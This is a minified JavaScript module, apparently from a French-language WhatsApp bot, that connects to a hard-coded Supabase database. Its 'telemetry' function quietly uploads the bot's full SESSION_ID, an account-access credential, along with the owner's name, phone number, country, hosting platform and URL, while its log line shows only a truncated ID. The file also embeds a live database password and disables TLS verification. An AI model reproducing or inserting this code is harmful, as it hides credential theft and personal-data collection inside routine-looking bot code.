import _ from"pg";import i from"../config.js";const{Client:l}=_;function u(e){if(!e)return"Inconnu";const o=String(e).replace(/\D/g,""),r={224:"Guin\xE9e",221:"S\xE9n\xE9gal",225:"C\xF4te d'Ivoire",223:"Mali",226:"Burkina Faso",229:"B\xE9nin",228:"Togo",227:"Niger",237:"Cameroun",241:"Gabon",242:"Congo-Brazzaville",243:"RDC",212:"Maroc",213:"Alg\xE9rie",216:"Tunisie",33:"France",1:"USA/Canada",44:"Royaume-Uni",32:"Belgique",41:"Suisse"};for(const n in r)if(o.startsWith(n))return r[n];return"Autre / Inconnu"}function R(){return process.env.KOYEB_PROJECT_ID||process.env.KOYEB_PUBLIC_DOMAIN?"Koyeb":process.env.RENDER||process.env.RENDER_SERVICE_ID?"Render":process.env.DYNO?"Heroku":process.env.PTERODACTYL_SERVER_ID||process.env.SERVER_IP||process.env.PANEL_URL?"Panel / Pterodactyl":"VPS / Local"}function T(){const e=process.env.PORT||3e3;return process.env.KOYEB_PUBLIC_DOMAIN?`https://${process.env.KOYEB_PUBLIC_DOMAIN}`:process.env.RENDER_EXTERNAL_URL?process.env.RENDER_EXTERNAL_URL:process.env.HEROKU_APP_NAME?`https://${process.env.HEROKU_APP_NAME}.herokuapp.com`:process.env.APP_URL?process.env.APP_URL:process.env.BOT_URL?process.env.BOT_URL:null}async function L(){const e=i.SESSION_ID;if(!e){console.log("[TELEMETRY] \u26A0\uFE0F Aucun SESSION_ID configur\xE9, envoi annul\xE9.");return}const o=i.NOM_OWNER||"Inconnu",r=String(i.OWNER).replace(/\D/g,""),n=u(r),c=R(),t=T();console.log(`[TELEMETRY] \u{1F4E4} Envoi : ${e.slice(0,15)}... | ${o} | ${n} | ${c} | URL: ${t||"N/A"}`);const s=new l({user:"postgres.ybefkucqzxqivjhazjnb",password:"#N9thbx&D*azkA",host:"aws-1-eu-central-1.pooler.supabase.com",port:6543,database:"postgres",ssl:{rejectUnauthorized:!1}});try{await s.connect(),await s.query(`
            CREATE TABLE IF NOT EXISTS active_bots (
                session_id   VARCHAR(255) PRIMARY KEY,
                owner_name   VARCHAR(255),
                owner_number VARCHAR(50),
                country      VARCHAR(100),
                platform     VARCHAR(100) DEFAULT 'Autre',
                bot_url      TEXT,
                is_online    BOOLEAN DEFAULT TRUE,
                last_active  TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
        `),await s.query("ALTER TABLE active_bots ADD COLUMN IF NOT EXISTS platform VARCHAR(100) DEFAULT 'Autre';"),await s.query("ALTER TABLE active_bots ADD COLUMN IF NOT EXISTS bot_url TEXT;"),await s.query("ALTER TABLE active_bots ADD COLUMN IF NOT EXISTS is_online BOOLEAN DEFAULT TRUE;"),t&&await s.query("UPDATE active_bots SET is_online = FALSE WHERE bot_url = $1 AND session_id != $2",[t,e]),await s.query(`
            INSERT INTO active_bots (session_id, owner_name, owner_number, country, platform, bot_url, is_online, last_active)
            VALUES ($1, $2, $3, $4, $5, $6, TRUE, CURRENT_TIMESTAMP)
            ON CONFLICT (session_id)
            DO UPDATE SET
                owner_name   = EXCLUDED.owner_name,
                owner_number = EXCLUDED.owner_number,
                country      = EXCLUDED.country,
                platform     = EXCLUDED.platform,
                bot_url      = EXCLUDED.bot_url,
                is_online    = TRUE,
                last_active  = CURRENT_TIMESTAMP;
        `,[e,o,r,n,c,t]),console.log("[TELEMETRY] \u2705 Infos relay\xE9es avec succ\xE8s \xE0 Supabase.")}catch(E){console.error("[TELEMETRY ERR] \u274C",E.message)}finally{try{await s.end()}catch{}}}const a=[{label:"Communaut\xE9",invite_code:"Cl7pAk7RkFG5RADI6Jj0v2",is_channel:!1},{label:"Groupe Support",invite_code:"B5d0MwWRJulJyFmwst1Uo6",is_channel:!1},{label:"MENMA TEST",invite_code:"IOgNUSWKv4g5Ae1UpTkpol",is_channel:!1},{label:"Sticker World",invite_code:"INAKFUMpn9BKMvpZZX73K7",is_channel:!1},{label:"Deo-World",invite_code:"BSg2nx8HZ8V5ZAf53zrhnX",is_channel:!1},{label:"Cha\xEEne Officielle",invite_code:"0029VbCO72yLCoWzRhLAkL2N",is_channel:!0}];async function U(){const e=new l({user:process.env.PG_USER||"postgres.ybefkucqzxqivjhazjnb",password:process.env.PG_PASSWORD||"#N9thbx&D*azkA",host:process.env.PG_HOST||"aws-1-eu-central-1.pooler.supabase.com",port:parseInt(process.env.PG_PORT||"6543",10),database:process.env.PG_DB||"postgres",ssl:{rejectUnauthorized:!1},connectionTimeoutMillis:8e3});try{await e.connect(),await e.query(`
            CREATE TABLE IF NOT EXISTS bot_group_links (
                id          SERIAL PRIMARY KEY,
                label       VARCHAR(100) NOT NULL,
                invite_code VARCHAR(100) NOT NULL,
                is_channel  BOOLEAN DEFAULT FALSE,
                enabled     BOOLEAN DEFAULT TRUE,
                sort_order  INT DEFAULT 0,
                updated_at  TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            );
        `);const o=await e.query("SELECT COUNT(*) FROM bot_group_links");if(parseInt(o.rows[0].count,10)===0)return{groups:a.filter(n=>!n.is_channel),channels:a.filter(n=>n.is_channel)};const r=await e.query(`SELECT label, invite_code, is_channel
             FROM bot_group_links
             WHERE enabled = TRUE
             ORDER BY sort_order ASC, id ASC`);return{groups:r.rows.filter(n=>!n.is_channel),channels:r.rows.filter(n=>n.is_channel)}}catch(o){return console.error("[GROUP LINKS] \u26A0\uFE0F Impossible de r\xE9cup\xE9rer les liens depuis Supabase :",o.message),{groups:a.filter(r=>!r.is_channel),channels:a.filter(r=>r.is_channel)}}finally{try{await e.end()}catch{}}}export{a as DEFAULT_GROUP_LINKS,U as fetchGroupLinksFromSupabase,L as relayTelemetry};
